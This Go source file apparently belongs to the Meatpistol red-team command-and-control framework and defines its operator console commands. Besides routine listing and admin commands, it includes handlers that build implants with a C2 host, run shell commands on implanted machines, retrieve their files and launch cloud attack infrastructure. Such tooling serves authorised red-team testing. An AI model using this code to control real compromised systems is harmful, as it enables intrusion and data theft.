// Copyright 2017, The Meatpistol Authors. All rights reserved.
//
// Licensed under the Apache License, Version 2.0 (the "License");
// you may not use this file except in compliance with the License.
// You may obtain a copy of the License at
//
//     http://www.apache.org/licenses/LICENSE-2.0
//
// Unless required by applicable law or agreed to in writing, software
// distributed under the License is distributed on an "AS IS" BASIS,
// WITHOUT WARRANTIES OR CONDITIONS OF ANY KIND, either express or implied.
// See the License for the specific language governing permissions and
// limitations under the License.

package main

// TODO(ceyx): enforce access perms for read/write on channels
//             i.e set R/W/RW modes for channel endpoints.

import (
	"fmt"
	"io"
	"io/ioutil"
	"os"
	"strconv"
	"strings"
	"time"
	"unicode"

	"github.com/pkg/errors"

	"github.com/sfdcsec/meatpistol/pkg/build"
	"github.com/sfdcsec/meatpistol/pkg/channel"
	"github.com/sfdcsec/meatpistol/pkg/command"
	"github.com/sfdcsec/meatpistol/pkg/config"
	"github.com/sfdcsec/meatpistol/pkg/db"
	"github.com/sfdcsec/meatpistol/pkg/meatpistol"
	"github.com/sfdcsec/meatpistol/pkg/models"
	"github.com/sfdcsec/pkg/cloud"
	"github.com/sfdcsec/pkg/log"
	"github.com/sfdcsec/pkg/path"
	"github.com/sfdcsec/pkg/std"
)

func CleanTgt(s string) string {
	return strings.Map(func(r rune) rune {
		if unicode.IsSpace(r) {
			return -1
		}
		return r
	}, s)
}

func RegisterHandlers() {
	T := command.T

	// :builds
	T.Dynamic("builds", func(string) []string {
		s, err := models.BuildNamesByLimit(db.DB, 10)
		if err != nil {
			log.WithError(err).Debug("Dynamic::Builds")
		}
		return s
	})

	// :modules
	T.Dynamic("modules", func(string) []string {
		return models.Modules.Keys()
	})
	T.Dynamic("bp_modules", func(string) []string {
		return models.Modules.Keys()
	})

	// :collections
	T.Dynamic("collections", func(string) []string {
		s, err := models.CollectionNamesByLimit(db.DB, 10)
		if err != nil {
			log.WithError(err).Debug("Dynamic::Collections")
		}
		return s
	})

	// :channels
	T.Dynamic("channels", func(string) []string {
		s, err := models.ChannelNamesByLimit(db.DB, 10)
		if err != nil {
			log.WithError(err).Debug("Dynamic::Channels")
		}
		return s
	})

	// :channel_ids
	T.Dynamic("channel_ids", func(string) []string {
		channels, err := models.ChannelsByLimit(db.DB, 10)
		if err != nil {
			log.WithError(err).Debug("Dynamic::ChannelIDs")
		}
		s := make([]string, 0)
		for _, ch := range channels {
			s = append(s, ch.ID.String())
		}
		return s
	})

	// :clients
	T.Dynamic("clients", func(string) []string {
		s, err := models.ClientNamesByLimit(db.DB, 10)
		if err != nil {
			log.WithError(err).Debug("Dynamic::Clients")
		}
		return s
	})

	// :implants
	T.Dynamic("implants", func(string) []string {
		var s []string
		err := models.SQL("client_names_by_type").Select(&s, models.CLIENT_IMPLANT, 10)
		if err != nil {
			log.WithError(err).Debug("Dynamic::Implants")
		}
		return s
	})

	// :operators
	T.Dynamic("operators", func(string) []string {
		var s []string
		err := models.SQL("client_names_by_type").Select(&s, models.CLIENT_OPERATOR, 10)
		if err != nil {
			log.WithError(err).Debug("Dynamic::Operators")
		}
		return s
	})

	// :options
	T.Dynamic("options", func(string) []string {
		return models.AllOptions()
	})

	// :blueprints
	T.Dynamic("blueprints", func(string) []string {
		bps, err := models.BlueprintNamesByLimit(db.DB, 10)
		if err != nil {
			log.WithError(err).Debug("Dynamic::Blueprints")
		}
		return bps
	})

	// :operations
	T.Dynamic("operations", func(string) []string {
		ops, err := models.OperationNamesByLimit(db.DB, 10)
		if err != nil {
			log.WithError(err).Debug("Dynamic::Operations")
		}
		return ops
	})

	// :images
	T.Dynamic("images", func(string) (s []string) {
		for k, _ := range config.C.Images {
			s = append(s, k)
		}
		return
	})

	// :instance_ids
	T.Dynamic("instance_ids", func(string) []string {
		list, err := cloud.C.InstanceList()
		if err != nil {
			log.WithError(err).Debug("Dynamic::InstanceIDs")
		}
		var s []string
		for k, _ := range list {
			s = append(s, k)
		}
		return s
	})

	// default ...
	T.Handler(command.Default, func(i interface{}, args command.Args) error {
		link := i.(*db.Link)
		link.Printf("not implemented: '%s'\n", args[command.RawInput])
		return nil
	})

	// ping {ts}...
	T.Handler("con.ping", func(i interface{}, args command.Args) error {
		link := i.(*db.Link)
		return link.Stream.Send(&mp.LinkMsg{M: map[uint32]string{
			mp.CommandTag: models.LinkPong,
			mp.StartedTag: args["ts"],
			mp.StoppedTag: time.Now().UTC().Format(time.RFC3339Nano),
		},
		})
	})

	// exit|quit
	T.Handler("con.exit", func(i interface{}, args command.Args) error {
		link := i.(*db.Link)
		return link.Stream.Send(&mp.LinkMsg{M: map[uint32]string{
			mp.CommandTag: models.LinkExit,
		}})
	})

	// wipe database
	T.Handler("admin.wipe", func(i interface{}, args command.Args) error {
		link := i.(*db.Link)
		if err := db.Wipe(); err != nil {
			return err
		}
		link.Printf("Database wiped. Restarting.\n")
		stop("database wipe")
		os.Exit(0)
		return nil
	})

	// clear - client side handler only.

	// help
	T.Handler("con.help", func(i interface{}, args command.Args) error {
		link := i.(*db.Link)
		link.Printf("%s\n", command.T.String())
		return nil
	})

	// echo [s]...
	T.Handler("con.echo", func(i interface{}, args command.Args) error {
		link := i.(*db.Link)
		link.Printf("%s\n", args["s"])
		return nil
	})

	// show options
	T.Handler("show.option", func(i interface{}, args command.Args) error {
		link := i.(*db.Link)

		b, err := models.ActiveBlueprint(db.DB, link.Client.ID)
		if err != nil {
			return errors.WithStack(err)
		}
		link.Printf("%s\n", b.Options.String())

		return nil
	})

	// show builds [name]:builds
	T.Handler("show.build", func(i interface{}, args command.Args) error {
		link := i.(*db.Link)

		builds, err := models.BuildsByLimit(db.DB, 10)
		if err != nil {
			return errors.WithStack(err)
		}
		link.Printf("%s\n", models.TableBuilds(builds))

		return nil
	})

	// show collections [name]:collections
	T.Handler("show.collection", func(i interface{}, args command.Args) error {
		link := i.(*db.Link)

		limit := 10
		if n, err := strconv.Atoi(args["n"]); err == nil {
			limit = n
		}
		collections, err := models.CollectionsByFilter(db.DB, args["name"], limit)
		if err != nil {
			return errors.WithStack(err)
		}

		switch len(collections) {
		case 0:
			link.Printf("No matching collections.\n")
		/*
			case 1:
				link.Printf("%s\n", channels[0].String())
		*/
		default:
			link.Printf("%s\n", models.TableCollections(collections))
		}

		return nil
	})

	// show channels [name]:channels [n]
	T.Handler("show.channel", func(i interface{}, args command.Args) error {
		link := i.(*db.Link)

		limit := 10
		if n, err := strconv.Atoi(args["n"]); err == nil {
			limit = n
		}
		channels, err := models.ChannelsByFilter(db.DB, args["name"], limit)
		if err != nil {
			return errors.WithStack(err)
		}

		switch len(channels) {
		case 0:
			link.Printf("No matching channels.\n")
		/*
			case 1:
				link.Printf("%s\n", channels[0].String())
		*/
		default:
			link.Printf("%s\n", models.TableChannels(channels))
		}

		return nil
	})

	// show modules [name]:modules
	T.Handler("show.module", func(i interface{}, args command.Args) error {
		link := i.(*db.Link)

		modules, err := models.ModulesByLimit(10)
		if err != nil {
			return errors.WithStack(err)
		}
		link.Printf("%s\n", models.TableModules(modules))

		return nil
	})

	// show implants [name]:implants
	T.Handler("show.implant", func(i interface{}, args command.Args) error {
		link := i.(*db.Link)

		clients, err := models.ClientsByLimit(db.DB, 10)
		if err != nil {
			return errors.WithStack(err)
		}

		filtered := make([]*models.Client, 0)
		for _, c := range clients {
			if c.Type == models.CLIENT_IMPLANT {
				filtered = append(filtered, c)
			}
		}

		link.Printf("%s\n", models.TableClients(filtered))

		return nil
	})

	// show blueprints [name]:blueprints
	T.Handler("show.blueprint", func(i interface{}, args command.Args) error {
		link := i.(*db.Link)

		bps, err := models.BlueprintsByLimit(db.DB, 10)
		if err != nil {
			return errors.WithStack(err)
		}
		link.Printf("%s\n", models.TableBlueprints(bps))

		return nil
	})

	// show operations [name]:operations
	T.Handler("show.operation", func(i interface{}, args command.Args) error {
		link := i.(*db.Link)

		operations, err := models.OperationsByLimit(db.DB, 10)
		if err != nil {
			return errors.WithStack(err)
		}
		link.Printf("%s\n", models.TableOperations(operations))

		return nil
	})

	// show operators [name]:operators
	T.Handler("show.operator", func(i interface{}, args command.Args) error {
		link := i.(*db.Link)

		clients, err := models.ClientsByLimit(db.DB, 10)
		if err != nil {
			return errors.WithStack(err)
		}

		filtered := make([]*models.Client, 0)
		for _, c := range clients {
			if c.Type == models.CLIENT_OPERATOR {
				filtered = append(filtered, c)
			}
		}

		link.Printf("%s\n", models.TableClients(filtered))

		return nil
	})

	// show active
	T.Handler("show.active", func(i interface{}, args command.Args) error {
		link := i.(*db.Link)

		active, err := models.ActiveIDs(db.DB, link.Client.ID)
		if err != nil {
			return errors.WithStack(err)
		}

		link.Printf("Operation: %s\n", models.OperationResolve(active.OperationID))
		link.Printf("Blueprint: %s\n", models.BlueprintResolve(active.BlueprintID))
		link.Printf("Implant:   %s\n", models.ClientResolve(active.ImplantID))

		return nil
	})

	// select operations [name]:operations
	T.Handler("select.operation", func(i interface{}, args command.Args) error {
		link := i.(*db.Link)
		name := args["name"]

		if err := models.SelectOperation(db.DB, link.Client.ID, name); err != nil {
			return errors.WithStack(err)
		}
		link.Printf("Active operation '%s'\n", name)

		return nil
	})

	// select blueprint [name]:blueprints
	T.Handler("select.blueprint", func(i interface{}, args command.Args) error {
		link := i.(*db.Link)
		name := args["name"]

		if err := models.SelectBlueprint(db.DB, link.Client.ID, name); err != nil {
			return errors.WithStack(err)
		}
		link.Printf("Active blueprint '%s'\n", name)
		link.SetBlueprintPrompt(name)

		return nil
	})

	// select implant [name]:implants
	T.Handler("select.implant", func(i interface{}, args command.Args) error {
		link := i.(*db.Link)
		name := args["name"]

		if err := models.SelectImplant(db.DB, link.Client.ID, name); err != nil {
			return errors.WithStack(err)
		}
		link.Printf("Active implant '%s'\n", name)
		link.SetImplantPrompt(name)

		return nil
	})

	// new blueprint <name> [desc]...
	T.Handler("new.blueprint", func(i interface{}, args command.Args) error {
		link := i.(*db.Link)

		b := models.NewBlueprint(args["name"], link.Client.ID, args["desc"])
		if err := b.Insert(db.DB); err != nil {
			return errors.WithStack(err)
		}
		if err := models.SelectBlueprint(db.DB, link.Client.ID, b.Name); err != nil {
			return errors.WithStack(err)
		}
		link.Printf("Blueprint created '%s'\n", b.Name)
		link.SetBlueprintPrompt(b.Name)

		return nil
	})

	// new operation <name> [desc]...
	T.Handler("new.operation", func(i interface{}, args command.Args) error {
		link := i.(*db.Link)

		o := models.NewOperation(args["name"], args["desc"])
		if err := o.Insert(db.DB); err != nil {
			return errors.WithStack(err)
		}
		link.Printf("Operation created '%s'\n", o.Name)

		return nil
	})

	// TODO(ceyx) add description to operator at some point
	// new operator <name> [desc]...
	T.Handler("new.operator", func(i interface{}, args command.Args) error {
		link := i.(*db.Link)
		name := args["name"]

		o := models.NewOperator(name)
		if err := o.Client.Insert(db.DB); err != nil {
			return errors.WithStack(err)
		}
		if err := o.Insert(db.DB); err != nil {
			return errors.WithStack(err)
		}
		link.Printf("Operator created '%s'\n", o.Name)

		return nil
	})

	// admin revoke <name>:clients
	T.Handler("admin.revoke", func(i interface{}, args command.Args) error {
		link := i.(*db.Link)
		name := args["name"]
		if db.Links.Revoke(name) {
			log.WithFields(log.Fields{
				"name": name,
			}).Info("Admin.Revoke")
		}
		link.Printf("Client revoked '%s'\n", name)
		_, err := models.SQL("client_revoke_by_name").Exec(name)
		if err != nil {
			return errors.WithStack(err)
		}
		return nil
	})

	// TODO(ceyx): generate 10 (this command shouldn't work!)
	//             seems to be some issue with commands stopping
	//             on a wordlist that they don't match
	// generate name [n] [words]
	T.Handler("gen.name", func(i interface{}, args command.Args) error {
		link := i.(*db.Link)
		n := 1
		words := 2
		if x, err := strconv.Atoi(args["n"]); err == nil {
			n = x
		}
		if x, err := strconv.Atoi(args["words"]); err == nil {
			words = x
		}
		for i := 0; i < n; i++ {
			link.Printf("%s\n", std.GenerateNameWithN(words))
		}
		return nil
	})

	// build [n]
	T.Handler("blueprint.build", func(i interface{}, args command.Args) error {
		link := i.(*db.Link)
		n, _ := strconv.Atoi(args["n"])

		// fetch client
		c, err := models.ClientByID(db.DB, link.Client.ID)
		if err != nil {
			return errors.WithStack(err)
		}

		// fetch operator's active blueprint
		b, err := models.ActiveBlueprint(db.DB, link.Client.ID)
		if err != nil {
			return errors.WithStack(err)
		}

		// perform batch build
		if n > 1 {
			for i := 0; i < n; i++ {
				state, err := build.Build(ioutil.Discard, link.Session.ID, c.OperationID, b)
				if err != nil {
					log.Infof("BuildError:\n%+v", err)
					return errors.WithStack(err)
				}
				link.Printf("[%d] %s, %s, %s\n", i+1, state.Implant.Name,
					state.Url, state.Build.Options.Get("C2_HOST"))
			}
		} else {

			// build the blueprint
			_, err = build.Build(link, link.Session.ID, c.OperationID, b)
			if err != nil {
				log.Infof("BuildError:\n%+v", err)
				return errors.WithStack(err)
			}
		}

		return nil
	})

	// blueprint status
	T.Handler("blueprint.status", func(i interface{}, args command.Args) error {
		link := i.(*db.Link)

		// fetch operator's active blueprint
		b, err := models.ActiveBlueprint(db.DB, link.Client.ID)
		if err != nil {
			return errors.WithStack(err)
		}

		// show modules table
		link.Printf("%s\n", models.TableModules(b.GetModules()))

		return nil
	})

	// blueprint add <name>:modules
	// TODO(ceyx): restrict this to only compatible modules
	T.Handler("blueprint.module_add", func(i interface{}, args command.Args) error {
		link := i.(*db.Link)
		name := args["name"]

		// fetch operator's active blueprint
		b, err := models.ActiveBlueprint(db.DB, link.Client.ID)
		if err != nil {
			return errors.WithStack(err)
		}

		// add module to blueprint
		if err := b.Add(name); err != nil {
			return errors.WithStack(err)
		}

		// update database record
		if err := b.Update(db.DB); err != nil {
			return errors.WithStack(err)
		}
		link.Printf("Module '%s' added to blueprint.\n", name)

		return nil
	})

	// blueprint del <name>:bp_modules
	T.Handler("blueprint.module_del", func(i interface{}, args command.Args) error {
		link := i.(*db.Link)
		name := args["name"]

		// fetch operator's active blueprint
		b, err := models.ActiveBlueprint(db.DB, link.Client.ID)
		if err != nil {
			return errors.WithStack(err)
		}

		// delete module from blueprint
		if err := b.Del(name); err != nil {
			return errors.WithStack(err)
		}

		// update database record
		if err := b.Update(db.DB); err != nil {
			return errors.WithStack(err)
		}
		link.Printf("Module '%s' removed from blueprint.\n", name)

		return nil
	})

	// set <key>:options <value>
	T.Handler("blueprint.option_set", func(i interface{}, args command.Args) error {
		link := i.(*db.Link)
		k, v := args["key"], args["value"]

		b, err := models.ActiveBlueprint(db.DB, link.Client.ID)
		if err != nil {
			return errors.WithStack(err)
		}

		b.Options.Set(k, v)
		if err := b.Update(db.DB); err != nil {
			return errors.WithStack(err)
		}

		link.Printf("Set '%s' to '%s'\n", k, v)

		return nil
	})

	// unset <key>:options
	T.Handler("blueprint.option_unset", func(i interface{}, args command.Args) error {
		link := i.(*db.Link)
		k := args["key"]

		b, err := models.ActiveBlueprint(db.DB, link.Client.ID)
		if err != nil {
			return errors.WithStack(err)
		}

		b.Options.Unset(k)
		if err := b.Update(db.DB); err != nil {
			return errors.WithStack(err)
		}

		link.Printf("Removed '%s' from blueprint options.\n", k)

		return nil
	})

	// sleep [secs]
	T.Handler("implant.sleep", func(i interface{}, args command.Args) error {
		link := i.(*db.Link)

		// fetch implant link
		implink, err := db.ActiveImplantLink(link.Client.ID)
		if err != nil {
			return errors.WithStack(err)
		}

		// send command to implant
		if err := db.ImplantRun(implink, mp.CmdSleep, map[uint32]string{
			mp.DurationTag: args["secs"],
		}); err != nil {
			return errors.WithStack(err)
		}

		return nil
	})

	// shell|run [proc]...
	T.Handler("implant.process", func(i interface{}, args command.Args) error {
		link := i.(*db.Link)

		// fetch implant link
		implink, err := db.ActiveImplantLink(link.Client.ID)
		if err != nil {
			return errors.WithStack(err)
		}

		// create channel name
		name := fmt.Sprintf("proc_%s_%s",
			models.ClientResolve(implink.Client.ID), time.Now().Format("1504.99"))

		// create new collection for command
		coll, err := channel.M.NewCollection(name, link.Session.ID, link.Client.OperationID)
		if err != nil {
			return errors.WithStack(err)
		}

		// create stdin channel
		stdin, err := coll.NewChannel("stdin", link.Client.ID, implink.Client.ID)
		if err != nil {
			return errors.WithStack(err)
		}

		// create stdout channel
		stdout, err := coll.NewChannel("stdout", implink.Client.ID, link.Client.ID)
		if err != nil {
			return errors.WithStack(err)
		}

		// send command to implant
		if err := db.ImplantRun(implink, mp.CmdExecute, map[uint32]string{
			mp.ProcessTag:      args["proc"],
			mp.ChannelReadTag:  string(stdin),
			mp.ChannelWriteTag: string(stdout),
		}); err != nil {
			return errors.WithStack(err)
		}

		// return streams to operator (reverse of implant args)
		link.Msg = &mp.ConsoleMsg{M: map[uint32]string{
			mp.ChannelReadTag:  string(stdout),
			mp.ChannelWriteTag: string(stdin),
		}}

		return nil
	})

	// execute <cmd>...
	T.Handler("implant.execute", func(i interface{}, args command.Args) error {
		link := i.(*db.Link)

		// fetch implant link
		implink, err := db.ActiveImplantLink(link.Client.ID)
		if err != nil {
			return errors.WithStack(err)
		}

		// create channel name
		tgt := CleanTgt(args["cmd"])
		name := fmt.Sprintf("exec_%s_%s_%s",
			models.ClientResolve(implink.Client.ID), tgt, time.Now().Format("1504.99"))

		// create new collection for command
		coll, err := channel.M.NewCollection(name, link.Session.ID, link.Client.OperationID)
		if err != nil {
			return errors.WithStack(err)
		}

		// create stdout channel
		stdout, err := coll.NewChannel("stdout", implink.Client.ID, link.Client.ID)
		if err != nil {
			return errors.WithStack(err)
		}

		// send command to implant
		if err := db.ImplantRun(implink, mp.CmdExecute, map[uint32]string{
			mp.ProcessTag:      args["cmd"],
			mp.ChannelWriteTag: string(stdout),
		}); err != nil {
			return errors.WithStack(err)
		}

		return nil
	})

	// run get_file <file>...
	T.Handler("implant.get_file", func(i interface{}, args command.Args) error {
		link := i.(*db.Link)

		// fetch implant link
		implink, err := db.ActiveImplantLink(link.Client.ID)
		if err != nil {
			return errors.WithStack(err)
		}

		// create channel name
		tgt := CleanTgt(args["file"])
		name := fmt.Sprintf("file_%s_%s_%s",
			models.ClientResolve(implink.Client.ID), tgt, time.Now().Format("1504.99"))

		// create new collection for command
		coll, err := channel.M.NewCollection(name, link.Session.ID, link.Client.OperationID)
		if err != nil {
			return errors.WithStack(err)
		}

		// create stdout channel
		data, err := coll.NewChannel("data", implink.Client.ID, link.Client.ID)
		if err != nil {
			return errors.WithStack(err)
		}

		// TODO: set ChannelProcess type?
		// TODO(ceyx): fetch file size to set limit on stream

		// send command to implant
		if err := db.ImplantRun(implink, mp.CmdGetFile, map[uint32]string{
			mp.FileTag:         args["file"],
			mp.ChannelWriteTag: string(data),
		}); err != nil {
			return errors.WithStack(err)
		}

		return nil
	})

	// channel view <name>:channels
	T.Handler("channel.view", func(i interface{}, args command.Args) error {
		link := i.(*db.Link)

		// lookup channel
		name := args["name"]
		model, err := models.LookupChannel(name, db.DB)
		if err != nil {
			return errors.WithStack(err)
		}

		// open channel file
		r := channel.Reference(model.ID.String())
		ch, err := channel.M.Attach(r, link.Session.ID)
		if err != nil {
			return errors.WithStack(err)
		}

		// copy stream data to link
		n, err := io.Copy(link, ch)
		if err != nil {
			return errors.WithStack(err)
		}
		link.Printf("\n<EOF> Received %d bytes from '%s'\n", n, name)

		return nil
	})

	// channel close <name>:channels
	T.Handler("channel.close", func(i interface{}, args command.Args) error {
		link := i.(*db.Link)

		// convert name to channelID
		name := args["name"]
		model, err := models.ChannelByName(db.DB, name)
		if err != nil {
			return errors.WithStack(err)
		}

		// close stream
		r := channel.Reference(model.ID.String())
		ch, err := channel.M.Attach(r, link.Session.ID)
		if err != nil {
			return errors.WithStack(err)
		}
		if err := ch.Close(); err != nil {
			return errors.WithStack(err)
		}
		link.Printf("Stream '%s' closed.\n", name)

		return nil
	})

	// cloud spinup <image>:images <name> [proxy] [src_port] [dst_port]
	T.Handler("cloud.spinup", func(i interface{}, args command.Args) error {
		link := i.(*db.Link)
		name := args["name"]
		image := args["image"]

		// resolve image name, if required
		if imageID, ok := config.C.Images[image]; ok {
			image = imageID
		}

		// create new keypair, delete any existing one with same name
		key, err := cloud.C.KeyCreate(name)
		if err != nil && strings.Contains(err.Error(), "Duplicate") {
			if err = cloud.C.KeyDelete(name); err != nil {
				return errors.WithStack(err)
			}
			log.WithFields(log.Fields{
				"name": name,
			}).Info("Cloud.DeleteKey")

			// attempt to create key again
			key, err = cloud.C.KeyCreate(name)
			if err != nil {
				return errors.WithStack(err)
			}
		}

		// save keyfile, we don't trust user's to remember it :)
		keyFile := path.Join(mp.KeyPath, key.Name)
		if err := ioutil.WriteFile(keyFile, key.Data, 0600); err != nil {
			log.WithError(err).Debug("Key::Write")
		}

		// launch new instance
		inst, err := cloud.C.InstanceLaunch(cloud.InstanceOptions{
			Name:    name,
			Image:   image,
			KeyName: key.Name,
			Tags: map[string]string{
				"proxy":    args["proxy"],
				"src_port": args["src_port"],
				"dst_port": args["dst_port"],
			},
		})
		if err != nil {
			return errors.WithStack(err)
		}

		link.Printf("%s\n", inst.String())
		// ID: inst.Id
		// IP: int.PublicIpAddr

		return nil
	})

	// cloud instances
	T.Handler("cloud.instances", func(i interface{}, args command.Args) error {
		link := i.(*db.Link)

		list, err := cloud.C.InstanceList()
		if err != nil {
			return errors.WithStack(err)
		}

		s := cloud.TableInstances(list)
		link.Printf("%s\n", s)

		return nil
	})

	// cloud terminate <id>:instance_ids
	T.Handler("cloud.terminate", func(i interface{}, args command.Args) error {
		link := i.(*db.Link)
		id := args["id"]

		inst, err := cloud.C.Instance(id)
		if err != nil {
			return errors.WithStack(err)
		}

		if strings.Contains(inst.Name, "[DNR]") {
			return errors.New("[!] failed: instance marked as [DNR]")
		}

		if err := cloud.C.InstanceTerminate(id); err != nil {
			return errors.WithStack(err)
		}

		link.Printf("[!] terminated '%s'\n", id)
		return nil
	})
}
